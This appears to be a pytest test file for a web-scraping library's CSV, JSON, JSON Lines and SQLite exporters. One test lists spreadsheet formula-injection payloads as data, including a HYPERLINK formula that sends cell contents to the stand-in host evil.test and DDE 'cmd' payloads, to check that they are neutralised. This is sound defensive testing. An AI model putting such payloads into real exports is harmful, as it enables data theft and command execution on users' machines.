from __future__ import annotations

import csv
import io
import json

import pytest

from scrapekit.exporters import (
    CSVExporter,
    JSONExporter,
    JSONLinesExporter,
    SQLiteExporter,
    detect_format,
    open_exporter,
)
from tests.conftest import query

FIELDS = ["title", "price", "tags", "in_stock", "meta"]
ITEMS = [
    {"title": "Café ☕", "price": 3.5, "tags": ["a", "b"], "in_stock": True, "meta": {"k": 1}},
    {"title": "Plain", "price": None, "tags": [], "in_stock": False, "meta": None},
]


def test_csv(tmp_path):
    path = tmp_path / "out" / "items.csv"
    with open_exporter(path, FIELDS) as out:
        out.write_all(ITEMS)
    rows = list(csv.DictReader(io.StringIO(path.read_text(encoding="utf-8-sig"))))
    assert rows[0] == {
        "title": "Café ☕",
        "price": "3.5",
        "tags": "a; b",
        "in_stock": "true",
        "meta": '{"k": 1}',
    }
    assert rows[1]["price"] == ""
    assert rows[1]["in_stock"] == "false"
    assert out.count == 2


def test_excel_can_tell_that_a_csv_is_utf_8(tmp_path):
    for name, raw, start in (("a.csv", False, b"\xef\xbb\xbfprice"), ("b.csv", True, b"price")):
        with open_exporter(tmp_path / name, ["price"], raw_csv=raw) as out:
            out.write({"price": "£5 کتاب"})
        content = (tmp_path / name).read_bytes()
        assert content.startswith(start)
        assert "£5 کتاب".encode() in content


@pytest.mark.parametrize(
    ("scraped", "safe"),
    [
        ('=HYPERLINK("http://evil.test?"&A1,"Click")', False),
        ("@SUM(A1:A9)", False),
        ("+1+cmd|' /C calc'!A0", False),
        ("-2+3+cmd|' /C calc'!A0", False),
        ("\t=1+1", False),
        ("- Free returns", False),
        ("+92 (300) 123-4567", True),
        ("-20%", True),
        ("-", True),
        ("a=b", True),
        ("", True),
        (-5, True),
        (-5.5, True),
    ],
)
def test_scraped_text_cannot_run_in_a_spreadsheet(scraped, safe):
    for raw in (False, True):
        buffer = io.StringIO()
        with CSVExporter(buffer, ["a", "b"], raw=raw) as out:
            out.write({"a": scraped, "b": "x"})
        buffer.seek(0)
        cell = next(csv.DictReader(buffer))["a"]
        assert cell == (str(scraped) if safe or raw else f"'{scraped}")


def test_csv_ignores_unknown_keys():
    buf = io.StringIO()
    with CSVExporter(buf, ["a"]) as out:
        out.write({"a": 1, "b": 2})
    assert buf.getvalue().splitlines() == ["a", "1"]


def test_json_array(tmp_path):
    path = tmp_path / "items.json"
    with open_exporter(path, FIELDS) as out:
        out.write_all(ITEMS)
    assert json.loads(path.read_text(encoding="utf-8")) == ITEMS


def test_empty_json_is_valid(tmp_path):
    path = tmp_path / "empty.json"
    with JSONExporter(path, FIELDS):
        pass
    assert json.loads(path.read_text()) == []


def test_jsonl(tmp_path):
    path = tmp_path / "items.jsonl"
    with JSONLinesExporter(path, FIELDS) as out:
        out.write_all(ITEMS)
    lines = path.read_text(encoding="utf-8").splitlines()
    assert [json.loads(line) for line in lines] == ITEMS


def test_dash_means_stdout(capsys):
    with open_exporter("-", ["a"]) as out:
        out.write({"a": 1})
    assert capsys.readouterr().out == '{"a": 1}\n'


def test_sqlite_creates_and_appends(tmp_path):
    path = tmp_path / "items.db"
    for _ in range(2):
        with open_exporter(path, FIELDS, table="books") as out:
            out.write_all(ITEMS)
    rows = query(path, "SELECT title, price, tags, in_stock, meta FROM books")
    assert len(rows) == 4
    assert rows[0] == ("Café ☕", 3.5, '["a", "b"]', 1, '{"k": 1}')
    assert rows[1] == ("Plain", None, "[]", 0, None)


def test_sqlite_replace(tmp_path):
    path = tmp_path / "items.db"
    with open_exporter(path, FIELDS) as out:
        out.write_all(ITEMS)
    with open_exporter(path, FIELDS, replace=True) as out:
        out.write(ITEMS[0])
    assert query(path, "SELECT COUNT(*) FROM items") == [(1,)]


def test_sqlite_adds_new_columns(tmp_path):
    path = tmp_path / "items.db"
    with SQLiteExporter(path, ["a"]) as out:
        out.write({"a": 1})
    with SQLiteExporter(path, ["a", "scraped_at"]) as out:
        out.write({"a": 2, "scraped_at": "2026-01-01T00:00:00+00:00"})
    rows = query(path, "SELECT a, scraped_at FROM items")
    assert rows == [(1, None), (2, "2026-01-01T00:00:00+00:00")]


def test_sqlite_quotes_awkward_names(tmp_path):
    path = tmp_path / "x.db"
    with SQLiteExporter(path, ['we"ird col'], table="my table") as out:
        out.write({'we"ird col': "ok"})
    assert query(path, 'SELECT * FROM "my table"') == [("ok",)]


def test_sqlite_commits_in_batches(tmp_path):
    path = tmp_path / "many.db"
    with SQLiteExporter(path, ["n"]) as out:
        out.write_all({"n": i} for i in range(1200))
    assert query(path, "SELECT COUNT(*) FROM items") == [(1200,)]


@pytest.mark.parametrize(
    ("name", "fmt"),
    [
        ("a.csv", "csv"),
        ("a.JSON", "json"),
        ("a.jsonl", "jsonl"),
        ("a.ndjson", "jsonl"),
        ("a.db", "sqlite"),
        ("a.sqlite3", "sqlite"),
        ("-", "jsonl"),
    ],
)
def test_detect_format(name, fmt):
    assert detect_format(name) == fmt


def test_unknown_extension():
    with pytest.raises(ValueError, match="cannot tell the format"):
        detect_format("data.xlsx")


def test_explicit_format_wins(tmp_path):
    path = tmp_path / "data.txt"
    with open_exporter(path, ["a"], fmt="csv") as out:
        out.write({"a": 1})
    assert path.read_text(encoding="utf-8-sig").splitlines() == ["a", "1"]


def test_sqlite_needs_a_file():
    with pytest.raises(ValueError, match="needs a file path"):
        open_exporter("-", ["a"], fmt="sqlite")


def test_unknown_format():
    with pytest.raises(ValueError, match="unknown format"):
        open_exporter("x.csv", ["a"], fmt="xml")


def crash(path, items, **options):
    """A run that gets these items and then dies."""
    with open_exporter(path, list(items[0]), **options) as out:
        out.write_all(items)
        raise RuntimeError("the site went away")


@pytest.mark.parametrize("name", ["out.csv", "out.json", "out.jsonl"])
def test_a_run_that_fails_leaves_the_last_good_file_alone(tmp_path, name):
    path, partial = tmp_path / name, tmp_path / f"{name}.partial"
    with open_exporter(path, ["a"]) as out:
        out.write({"a": "yesterday"})
    good = path.read_bytes()

    with pytest.raises(RuntimeError):
        crash(path, [{"a": "today"}])
    assert path.read_bytes() == good
    assert "today" in partial.read_text(encoding="utf-8")
    if name == "out.json":
        assert json.loads(partial.read_text(encoding="utf-8")) == [{"a": "today"}]

    with open_exporter(path, ["a"]) as out:
        out.write({"a": "tomorrow"})
    assert "tomorrow" in path.read_text(encoding="utf-8")
    assert [p.name for p in tmp_path.iterdir()] == [name]


def test_replacing_a_table_only_happens_when_the_run_is_over(tmp_path):
    db = tmp_path / "prices.db"
    with open_exporter(db, ["a"]) as out:
        out.write({"a": "yesterday"})
    with pytest.raises(RuntimeError):
        crash(db, [{"a": "today", "b": 1}] * 600, replace=True)
    assert query(db, "SELECT * FROM items") == [("yesterday",)]
    with open_exporter(db, ["a", "b"], replace=True) as out:
        out.write({"a": "today"})
    assert query(db, "SELECT * FROM items") == [("today", None)]


def test_appending_keeps_what_came_in_before_a_failure(tmp_path):
    db = tmp_path / "prices.db"
    with pytest.raises(RuntimeError):
        crash(db, [{"a": 1}])
    assert query(db, "SELECT * FROM items") == [(1,)]
